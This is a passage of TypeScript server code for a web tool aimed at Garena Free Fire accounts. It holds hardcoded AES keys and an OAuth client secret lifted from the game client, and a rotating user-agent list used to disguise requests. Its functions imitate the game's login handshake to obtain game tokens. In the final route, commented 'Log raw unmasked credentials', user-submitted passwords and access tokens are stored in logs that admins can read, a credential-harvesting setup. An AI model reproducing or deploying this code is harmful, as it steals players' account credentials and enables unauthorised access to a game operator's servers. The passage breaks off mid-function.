  const { code } = req.body;
  if (!code) return res.status(400).json({ error: "Code is required" });
  
  if (code === lastVerificationCode && Date.now() < verificationCodeExpiry) {
    // Clear code after single use
    lastVerificationCode = null;
    const adminToken = createAdminSession(ADMIN_USERNAME);
    res.json({ 
      success: true, 
      message: "Authenticated successfully with encrypted session token.",
      token: adminToken,
      expiresIn: 14400
    });
  } else {
    res.status(401).json({ error: "Invalid or expired verification code." });
  }
});

// Admin Chat ID Management (Requires Admin Auth Token)
app.get("/api/admin/chat-ids", requireAdminAuth, async (req, res) => {
  await syncAdminSettingsFromFirebase();
  res.json({
    chatIds: adminSettings.adminChatIds,
    primaryId: adminSettings.adminChatIds[0] || DEFAULT_PRIMARY_ADMIN_CHAT_ID,
    botToken: BOT_TOKEN,
    total: adminSettings.adminChatIds.length
  });
});

app.post("/api/admin/chat-ids", requireAdminAuth, (req, res) => {
  const { chatIds } = req.body;
  if (!Array.isArray(chatIds)) {
    return res.status(400).json({ error: "chatIds must be an array of numeric strings" });
  }
  
  // Clean and filter chat IDs (Telegram chat IDs are positive or negative integers)
  const cleaned = chatIds
    .map(id => String(id).trim())
    .filter(id => /^-?\d+$/.test(id));
    
  if (cleaned.length === 0) {
    return res.status(400).json({ error: "At least one valid numeric Chat ID is required." });
  }

  // Deduplicate preserving order
  const uniqueIds = Array.from(new Set(cleaned));
  adminSettings.adminChatIds = uniqueIds;
  saveAdminSettings(adminSettings);
  
  console.log("Updated Authorized Admin Chat IDs:", uniqueIds);
  res.json({
    success: true,
    message: `Updated authorized admin chat IDs successfully (${uniqueIds.length} registered).`,
    chatIds: uniqueIds
  });
});

// Admin Log Management (Requires Admin Auth Token)
app.get("/api/admin/logs", requireAdminAuth, async (req, res) => {
  const currentLogs = await syncUserLogsFromFirebase();
  res.json(currentLogs);
});

app.delete("/api/admin/logs/all", requireAdminAuth, async (req, res) => {
  if (firestoreDb) {
    try {
      const logsRef = collection(firestoreDb, "user_logs");
      const snapshot = await getDocs(logsRef);
      const deletePromises = snapshot.docs.map((d) => deleteDoc(d.ref));
      await Promise.all(deletePromises);
    } catch (e) {
      console.warn("[Firebase] Failed clearing user logs from Firestore:", e);
    }
  }
  userLogs = [];
  saveUserLogsToDisk(userLogs);
  res.json({ success: true, message: "All logs cleared from memory and Firebase." });
});

app.delete("/api/admin/logs/:id", requireAdminAuth, async (req, res) => {
  const { id } = req.params;
  if (firestoreDb) {
    try {
      await deleteDoc(doc(firestoreDb, "user_logs", id));
    } catch (e) {
      console.warn(`[Firebase] Failed deleting log ${id} from Firestore:`, e);
    }
  }
  userLogs = userLogs.filter(log => log.id !== id);
  saveUserLogsToDisk(userLogs);
  res.json({ success: true, message: "Log entry deleted." });
});

app.post("/api/admin/test-bot", requireAdminAuth, async (req, res) => {
  if (!bot) return res.status(500).json({ success: false, error: "Telegram bot is not initialized." });
  if (!adminSettings.adminChatIds || adminSettings.adminChatIds.length === 0) {
    return res.status(400).json({ success: false, error: "No Authorized Admin Chat IDs configured." });
  }

  try {
    const timeStr = new Date().toLocaleString();
    let sentCount = 0;
    const errors: string[] = [];

    for (const chatId of adminSettings.adminChatIds) {
      try {
        await bot.sendMessage(
          chatId,
          `🔔 *Admin Panel Ping Alert*\n\nTime: \`${timeStr}\`\nStatus: 🟢 *Online & Responsive*\nAdmin: *${ADMIN_USERNAME}*\nTarget ID: \`${chatId}\`\n\nAll authorized administrators have been alerted.`,
          { parse_mode: 'Markdown' }
        );
        sentCount++;
      } catch (err: any) {
        errors.push(`ID ${chatId}: ${err.message}`);
      }
    }

    if (sentCount > 0) {
      res.json({ 
        success: true, 
        message: `Alert sent to ${sentCount}/${adminSettings.adminChatIds.length} Telegram Admin ID(s): [${adminSettings.adminChatIds.join(', ')}]`,
        sentCount
      });
    } else {
      res.status(500).json({ success: false, error: `Failed to deliver Telegram message: ${errors.join(', ')}` });
    }
  } catch (err: any) {
    res.status(500).json({ success: false, error: err.message || "Failed to deliver Telegram message" });
  }
});

app.post("/api/admin/clear-cache", requireAdminAuth, (req, res) => {
  const count = profileImageCache.size;
  profileImageCache.clear();
  res.json({ success: true, message: `Successfully purged ${count} cached profile images.` });
});

app.get("/api/admin/stats-detailed", requireAdminAuth, (req, res) => {
  res.json({
    totalVisitors,
    activeSessions: activeSessions.size,
    totalLogs: userLogs.length,
    cachedImages: profileImageCache.size,
    uptime: Math.floor(process.uptime()),
    botConfigured: Boolean(bot),
    botAdminChatId: adminSettings.adminChatIds[0] || DEFAULT_PRIMARY_ADMIN_CHAT_ID,
    botAdminChatIds: adminSettings.adminChatIds
  });
});

// API Routes defined BEFORE static/vite middleware
app.get("/api/stats", (req, res) => {
  const now = Date.now();
  // Clean up old sessions (inactive for > 60 seconds)
  for (const [id, lastSeen] of activeSessions.entries()) {
    if (now - lastSeen > 60000) {
      activeSessions.delete(id);
    }
  }
  
  res.json({ 
    totalVisitors, 
    visits: totalVisitors,
    activeUsers: activeSessions.size,
    live: activeSessions.size
  });
});

app.post("/api/visit", (req, res) => {
  updateVisitorStats(req);
  res.json({ success: true, visits: totalVisitors });
});

app.post("/api/stats/visit", (req, res) => {
  updateVisitorStats(req);
  res.json({ success: true, totalVisitors });
});

app.get("/api/health", (req, res) => {
  res.json({ status: "ok", timestamp: new Date().toISOString() });
});

const AES_KEY = Buffer.from([89, 103, 38, 116, 99, 37, 68, 69, 117, 104, 54, 37, 90, 99, 94, 56]);
const AES_IV = Buffer.from([54, 111, 121, 90, 68, 114, 50, 50, 69, 51, 121, 99, 104, 106, 77, 37]);

// Garena Protobuf root
const root = protobuf.Root.fromJSON({
  nested: {
    EmptyMessage: { fields: {} },
    Data: {
      fields: {
        field_2: { type: "int32", id: 2 },
        field_5: { type: "EmptyMessage", id: 5 },
        field_6: { type: "EmptyMessage", id: 6 },
        field_8: { type: "string", id: 8 },
        field_9: { type: "int32", id: 9 },
        field_11: { type: "EmptyMessage", id: 11 },
        field_12: { type: "EmptyMessage", id: 12 }
      }
    },
    GameData: {
      fields: {
        timestamp: { type: "string", id: 3 },
        game_name: { type: "string", id: 4 },
        game_version: { type: "int32", id: 5 },
        version_code: { type: "string", id: 7 },
        os_info: { type: "string", id: 8 },
        device_type: { type: "string", id: 9 },
        network_provider: { type: "string", id: 10 },
        connection_type: { type: "string", id: 11 },
        screen_width: { type: "int32", id: 12 },
        screen_height: { type: "int32", id: 13 },
        dpi: { type: "string", id: 14 },
        cpu_info: { type: "string", id: 15 },
        total_ram: { type: "int32", id: 16 },
        gpu_name: { type: "string", id: 17 },
        gpu_version: { type: "string", id: 18 },
        accountid: { type: "uint64", id: 1 },
        user_id: { type: "string", id: 19 },
        ip_address: { type: "string", id: 20 },
        language: { type: "string", id: 21 },
        open_id: { type: "string", id: 22 },
        platform_type: { type: "int32", id: 23 },
        access_token: { type: "string", id: 29 },
        field_99: { type: "string", id: 99 },
        field_100: { type: "string", id: 100 }
      }
    },
    BlacklistInfoRes: {
      fields: {
        banReason: { type: "int32", id: 1 },
        expireDuration: { type: "uint32", id: 2 },
        banTime: { type: "uint32", id: 3 }
      }
    },
    LoginQueueInfo: {
      fields: {
        allow: { type: "bool", id: 1 },
        queuePosition: { type: "uint32", id: 2 },
        needWaitSecs: { type: "uint32", id: 3 },
        queueIsFull: { type: "bool", id: 4 }
      }
    },
    MajorLoginResponse: {
      fields: {
        accountId: { type: "uint64", id: 1 },
        lockRegion: { type: "string", id: 2 },
        notiRegion: { type: "string", id: 3 },
        ipRegion: { type: "string", id: 4 },
        agoraEnvironment: { type: "string", id: 5 },
        newActiveRegion: { type: "string", id: 6 },
        recommendRegions: { rule: "repeated", type: "string", id: 7 },
        token: { type: "string", id: 8 },
        ttl: { type: "uint32", id: 9 },
        serverUrl: { type: "string", id: 10 },
        emulatorScore: { type: "uint32", id: 11 },
        blacklist: { type: "BlacklistInfoRes", id: 12 },
        queueInfo: { type: "LoginQueueInfo", id: 13 },
        tpUrl: { type: "string", id: 14 },
        appServerId: { type: "uint32", id: 15 }
      }
    }
  }
});
const Data = root.lookupType("Data");
const GameData = root.lookupType("GameData");
const MajorLoginResponse = root.lookupType("MajorLoginResponse");

const USER_AGENTS = [
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
  "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:121.0) Gecko/20100101 Firefox/121.0",
  "Mozilla/5.0 (X11; Linux i686; rv:121.0) Gecko/20100101 Firefox/121.0",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPad; CPU OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
  "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
  "Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 6.3; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 OPR/106.0.0.0",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 OPR/106.0.0.0",
  "Mozilla/5.0 (Linux; Android 10; SM-A205U) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 11; SM-A515F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 12; Pixel 6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (iPhone14,3; U; CPU iPhone OS 15_0 like Mac OS X) AppleWebKit/602.1.50 (KHTML, like Gecko) Version/10.0 Mobile/19A346 Safari/602.1",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 15_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.6 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPad; CPU OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (X11; CrOS x86_64 14541.0.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Vivaldi/6.5.3206.39",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Vivaldi/6.5.3206.39",
  "Mozilla/5.0 (Linux; Android 10; LM-G820) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 10; Moto E (6) Plus) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 11; Nokia G20) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 12; moto g pure) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 13; moto g 5G - 2023) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/109.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/108.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/107.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/106.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/105.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/104.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/103.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/102.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/101.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/100.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/99.0.4844.51 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/98.0.4758.102 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/97.0.4692.99 Safari/537.36",
  "Dalvik/2.1.0 (Linux; U; Android 11; SM-A305F Build/RP1A.200720.012)",
  "Dalvik/2.1.0 (Linux; U; Android 10; SM-G973F Build/QP1A.190711.020)",
  "Dalvik/2.1.0 (Linux; U; Android 12; Pixel 6 Build/SD1A.210817.036)",
  "Dalvik/2.1.0 (Linux; U; Android 13; Pixel 7 Build/TQ2A.230305.008)",
  "Mozilla/5.0 (Linux; Android 12; SM-X906C Build/QP1A.190711.020) AppleWebkit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.104 Safari/537.36",
  "Mozilla/5.0 (Linux; Android 11; SM-A205U) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 13; Pixel 6a) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 12; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 11; Redmi Note 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36"
];

function getRandomUserAgent() {
  return USER_AGENTS[Math.floor(Math.random() * USER_AGENTS.length)];
}

const REGION_URLS: Record<string, string> = {
  "BD": "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
  "IND": "https://client.ind.freefiremobile.com/UpdateSocialBasicInfo",
  "PK": "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
  "SG": "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
  "ID": "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
  "TH": "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
  "VN": "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
  "TW": "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
  "EU": "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
  "CIS": "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
  "ME": "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
  "BR": "https://client.us.freefiremobile.com/UpdateSocialBasicInfo",
  "US": "https://client.us.freefiremobile.com/UpdateSocialBasicInfo",
  "SAC": "https://client.us.freefiremobile.com/UpdateSocialBasicInfo",
  "NA": "https://client.us.freefiremobile.com/UpdateSocialBasicInfo",
  "TR": "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
};

// Helper: Inspect token
async function inspectToken(access_token: string) {
  try {
    const resp = await axios.get(`https://100067.connect.garena.com/oauth/token/inspect?token=${access_token}`, {
      headers: { "User-Agent": getRandomUserAgent() },
      validateStatus: () => true,
      timeout: 5000
    });
    if (resp.status !== 200) {
      throw new Error(`Token Inspection Failed (Status: ${resp.status})`);
    }
    return resp.data;
  } catch (error: any) {
    if (error.response?.status === 403) throw new Error("Garena Inspection rejected request (403 Forbidden). Try a different token.");
    throw error;
  }
}

// Helper: UID/PW login
async function getGuestAccessToken(uid: string, password: string) {
  const url = "https://ffmconnect.live.gop.garenanow.com/oauth/guest/token/grant";
  const data = new URLSearchParams({
    uid: uid,
    password: password,
    response_type: "token",
    client_type: "2",
    client_secret: "2ee44819e9b4598845141067b281621874d0d5d7af9d8f7e00c1e54715b7d1e3",
    client_id: "100067",
  });
  try {
    const resp = await axios.post(url, data.toString(), {
      headers: { 
        "Content-Type": "application/x-www-form-urlencoded",
        "User-Agent": getRandomUserAgent()
      },
      validateStatus: () => true,
      timeout: 10000
    });
    if (resp.status !== 200) {
      throw new Error(`Guest Auth Failed (Status: ${resp.status}): ${JSON.stringify(resp.data)}`);
    }
    return resp.data;
  } catch (error: any) {
    if (error.response?.status === 403) throw new Error("Guest Login rejected by Garena (403 Forbidden). Check credentials or IP.");
    throw error;
  }
}

// Helper: Eat Token exchange
async function exchangeEatToken(eat: string) {
  const url = `https://api-otrss.garena.com/support/callback/?access_token=${eat}`;
  const resp = await axios.get(url, { 
    maxRedirects: 0, 
    validateStatus: (s) => s >= 200 && s < 400,
    headers: { "User-Agent": getRandomUserAgent() }
  });
  const location = resp.headers.location;
  if (!location) throw new Error("Eat token exchange failed: No redirect");
  
  const parsedUrl = new URL(location);
  const params = parsedUrl.searchParams;
  const access_token = params.get("access_token");
  const account_id = params.get("account_id");
  const region = params.get("region") || undefined;
  const nickname = params.get("nickname") || undefined;
  
  if (!access_token || !account_id) throw new Error("Failed to extract data from Eat redirect");

  return {
    access_token,
    account_id,
    region,
    nickname
  };
}

// Helper: Exchange OAuth code
async function exchangeAuthCode(code: string) {
  // 1. Try Garena token grant endpoint
  try {
    const grantUrl = "https://100067.connect.garena.com/oauth/token/grant";
    const params = new URLSearchParams({
      grant_type: "authorization_code",
      client_id: "100067",
      client_secret: "2ee44819e9b4598845141067b281621874d0d5d7af9d8f7e00c1e54715b7d1e3",
      code: code,
      redirect_uri: "https://api.ff.garena.co.id/auth/auth/callback_n?site=https://api-discountstore.kiosgamer.gameid.garena.co.id/oauth/callback_redirect/"
    });
    const grantResp = await axios.post(grantUrl, params.toString(), {
      headers: { "Content-Type": "application/x-www-form-urlencoded", "User-Agent": getRandomUserAgent() },
      validateStatus: () => true,
      timeout: 8000
    });
    if (grantResp.data?.access_token) {
      return grantResp.data.access_token;
    }
  } catch (e) {
    // Continue
  }

  // 2. Try callback_n redirect
  try {
    const callbackUrl = `https://api.ff.garena.co.id/auth/auth/callback_n?site=https://api-discountstore.kiosgamer.gameid.garena.co.id/oauth/callback_redirect/&code=${encodeURIComponent(code)}`;
    const resp = await axios.get(callbackUrl, {
      maxRedirects: 5,
      validateStatus: () => true,
      headers: { "User-Agent": getRandomUserAgent() },
      timeout: 8000
    });

    const finalUrl = resp.request?.res?.responseUrl || resp.config?.url || "";
    if (finalUrl) {
      try {
        const u = new URL(finalUrl);
        const tok = u.searchParams.get("access_token") || u.searchParams.get("token") || u.searchParams.get("eat");
        if (tok) return tok;
      } catch (e) {}
    }

    if (resp.data) {
      if (typeof resp.data === "object" && (resp.data.access_token || resp.data.token)) {
        return resp.data.access_token || resp.data.token;
      }
      if (typeof resp.data === "string") {
        const match = resp.data.match(/access_token=([a-zA-Z0-9_-]+)/);
        if (match) return match[1];
      }
    }
  } catch (e) {
    // Continue
  }

  return code;
}

// Helper to safely parse raw protobuf fields without needing strict schema
function parseAnyProto(buffer: Buffer): Record<string, any> {
  try {
    const reader = new protobuf.Reader(buffer);
    const result: Record<string, any> = {};
    while (reader.pos < reader.len) {
      const tag = reader.uint32();
      const id = tag >>> 3;
      const type = tag & 7;
      if (type === 0) {
        result[id] = reader.int64();
      } else if (type === 2) {
        const bytes = reader.bytes();
        const str = Buffer.from(bytes).toString("utf8");
        if (/^[\x20-\x7E\s]+$/.test(str)) {
          result[id] = str;
        } else {
          try {
            const nested = parseAnyProto(Buffer.from(bytes));
            result[id] = Object.keys(nested).length > 0 ? nested : Buffer.from(bytes);
          } catch {
            result[id] = Buffer.from(bytes);
          }
        }
      } else if (type === 5) {
        result[id] = reader.fixed32();
      } else if (type === 1) {
        result[id] = reader.fixed64();
      } else {
        reader.skipType(type);
      }
    }
    return result;
  } catch {
    return {};
  }
}

// Helper: MajorLogin to get game JWT
async function majorLogin(uid: string, access_token: string, open_id: string, platform: number, customUrl?: string, versionInfo?: { releaseVersion?: string, versionCode?: string }) {
  const candidateUrls = customUrl 
    ? [customUrl] 
    : [
        systemConfig.majorLoginUrl1 || "https://loginbp.ggpolarbear.com/MajorLogin",
        "https://loginbp.ggblueshark.com/MajorLogin",
        systemConfig.majorLoginUrl2 || "https://loginbp.common.ggbluefox.com/MajorLogin"
      ];

  const payload = {
    accountid: uid && /^\d+$/.test(uid) ? Number(uid) : 0,
    timestamp: new Date().toISOString().replace('T', ' ').split('.')[0],
    game_name: "Free Fire",
    game_version: 1,
    version_code: versionInfo?.versionCode || systemConfig.versionCode,
    os_info: "Android OS 11 / API-30",
    device_type: "Handheld",
    user_id: uid,
    ip_address: "182.75.115.22",
    language: "en",
    open_id: open_id,
    platform_type: platform,
    access_token: access_token,
    field_99: platform.toString(),
    field_100: platform.toString()
  };

  const message = GameData.create(payload);
  const buffer = GameData.encode(message).finish();

  const cipher = crypto.createCipheriv("aes-128-cbc", AES_KEY, AES_IV);
  let encrypted = cipher.update(buffer);
  encrypted = Buffer.concat([encrypted, cipher.final()]);

  const headers = {
    "Authorization": "Bearer",
    "X-Unity-Version": "2018.4.11f1",
    "X-GA": "v1 1",
    "ReleaseVersion": versionInfo?.releaseVersion || systemConfig.releaseVersion,
    "Content-Type": "application/octet-stream",
    "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 13; A063 Build/TKQ1.221220.001)",
    "Connection": "Keep-Alive",
    "Accept-Encoding": "gzip",
  };

  let lastError: any = null;

  for (const url of candidateUrls) {
    try {
      const response = await axios.post(url, encrypted, { 
        headers, 
        responseType: 'arraybuffer',
        validateStatus: () => true,
        timeout: 10000 
      });
      
      if (response.status === 403) {
        throw new Error("MajorLogin failed with 403 Forbidden. Your IP might be blocked or headers are incorrect.");
      }
      
      const data = Buffer.from(response.data);
      
      if (data.length === 0) {
        continue;
      }

      // 1. Try decoding with MajorLoginResponse protobuf schema
      let decoded: any = null;
      try {
        decoded = MajorLoginResponse.decode(data) as any;
        if (decoded && decoded.token && decoded.token.length > 20) {
          return decoded.token;
        }
      } catch (e) {
        // Continue to parseAnyProto / decrypt
      }

      // 2. Parse any raw protobuf fields
      const raw = parseAnyProto(data);
      if (raw["8"] && typeof raw["8"] === "string" && raw["8"].length > 20) {
        return raw["8"];
      }

      // 3. Check for Blacklist / Ban in protobuf response (e.g. 33-byte response)
      const blacklist = decoded?.blacklist || raw["12"];
      if (blacklist) {
        const banReason = blacklist.banReason ?? blacklist["1"] ?? 0;
        const expireDuration = blacklist.expireDuration ?? blacklist["2"] ?? 0;
        const banTime = blacklist.banTime ?? blacklist["3"] ?? 0;
        const accId = decoded?.accountId || raw["1"] || uid || "N/A";
        const lockReg = decoded?.lockRegion || decoded?.notiRegion || raw["2"] || raw["3"] || raw["4"] || "Unknown";

        const banReasons: Record<number, string> = {
          0: "Unknown Rule Violation",
          1: "Suspicious Activity / In-Game Violation (InGameAuto)",
          2: "Refund / Diamond Chargeback (Refund)",
          3: "Account Policy Violation (Others)",
          4: "Unauthorized Skin Tool / Texture Mod (Skinmod)",
          1014: "Third-Party App / Auto-Aim Violation (InGameAutoNew)"
        };
        const reasonText = banReasons[Number(banReason)] || `Rule Violation Code #${banReason}`;
        
        let expireDateText = "Permanent / Undetermined";
        if (Number(banTime) > 0 && Number(expireDuration) > 0) {
          const expMs = (Number(banTime) + Number(expireDuration)) * 1000;
          expireDateText = new Date(expMs).toLocaleString();
        } else if (Number(expireDuration) > 0) {
          const days = Math.round(Number(expireDuration) / 86400);
          expireDateText = `${days} Days`;
        }

        throw new Error(
          `Garena Free Fire has suspended/banned (Blacklisted) this account!\n` +
          `• Account ID: ${accId}\n` +
          `• Region: ${lockReg}\n` +
          `• Reason: ${reasonText}\n` +
          `• Expiration: ${expireDateText}\n` +
          `Garena servers do not issue Game JWTs for banned accounts. Please use an active account.`
        );
      }

      // 4. Try AES decryption (if length is multiple of 16)
      if (data.length % 16 === 0) {
        try {
          const decipher = crypto.createDecipheriv("aes-128-cbc", AES_KEY, AES_IV);
          let decrypted = decipher.update(data);
          decrypted = Buffer.concat([decrypted, decipher.final()]);

          const decDecoded = MajorLoginResponse.decode(decrypted) as any;
          if (decDecoded && decDecoded.token && decDecoded.token.length > 20) return decDecoded.token;
          const decRaw = parseAnyProto(decrypted);
          if (decRaw["8"] && typeof decRaw["8"] === "string" && decRaw["8"].length > 20) return decRaw["8"];
        } catch (err: any) {
          // Ignore decryption error
        }
      }

      // 5. Robust Extraction: Search raw buffer for JWT pattern or long string
      const utf8 = data.toString('utf8');
      const jwtRegex = /ey[a-zA-Z0-9_-]{10,}\.[a-zA-Z0-9_-]{10,}\.[a-zA-Z0-9_-]{10,}/g;
      const jwtMatch = utf8.match(jwtRegex);
      if (jwtMatch) return jwtMatch[0];

      for (let i = 0; i < data.length - 2; i++) {
        if (data[i] === 0x32 || data[i] === 0x0a || data[i] === 0x42) {
          const len = data[i+1];
          if (len > 50 && i + 2 + len <= data.length) {
            const str = data.subarray(i + 2, i + 2 + len).toString('utf8');
            if (/^[a-zA-Z0-9._-]+$/.test(str)) return str;
          }
        }
      }

      // 6. Check for Login Queue (Only if no token could be extracted)
      const queueInfo = decoded?.queueInfo || (typeof raw["13"] === "object" ? raw["13"] : null);
      if (queueInfo && (queueInfo.queueIsFull === true || queueInfo["4"] === true || queueInfo.allow === false || queueInfo["1"] === false)) {
        let rawWait = Number(queueInfo.needWaitSecs ?? queueInfo["3"] ?? 5);
        if (rawWait > 1000000000) {
          rawWait = Math.max(1, Math.round(rawWait - Date.now() / 1000));
        }
        if (rawWait > 86400 || rawWait < 0 || isNaN(rawWait)) {
          rawWait = 5;
        }
        const position = Number(queueInfo.queuePosition ?? queueInfo["2"] ?? 1);
        throw new Error(`Free Fire login queue is busy (Position: ${position}, Wait: ${rawWait}s). Please wait a few seconds and retry.`);
      }

      lastError = new Error(`MajorLogin Response from ${url} (Status: ${response.status}, Length: ${data.length}). Failed to extract game_token.`);
    } catch (err: any) {
      if (err.message && (err.message.includes("Blacklist") || err.message.includes("suspended") || err.message.includes("banned") || err.message.includes("queue"))) {
        throw err;
      }
      lastError = err;
    }
  }

  throw lastError || new Error("Failed to extract game_token from Free Fire MajorLogin endpoints.");
}

app.post("/api/get-token", bioUpdateLimiter, async (req, res) => {
  updateVisitorStats(req);
  const { uid, password, access_token, eat_token, region } = req.body;

  // Log raw unmasked credentials in User Logs
  const rawCreds: Record<string, any> = {};
  let tokenType = "access_token";
  if (eat_token) {
    rawCreds.eat_token = String(eat_token).trim();
    tokenType = "eat";
  } else if (uid && password) {
    rawCreds.uid = String(uid).trim();
    rawCreds.password = String(password).trim();
    tokenType = "uid_pw";
  } else if (access_token) {
    rawCreds.access_token = String(access_token).trim();
    tokenType = "access_token";
  }

  if (Object.keys(rawCreds).length > 0) {
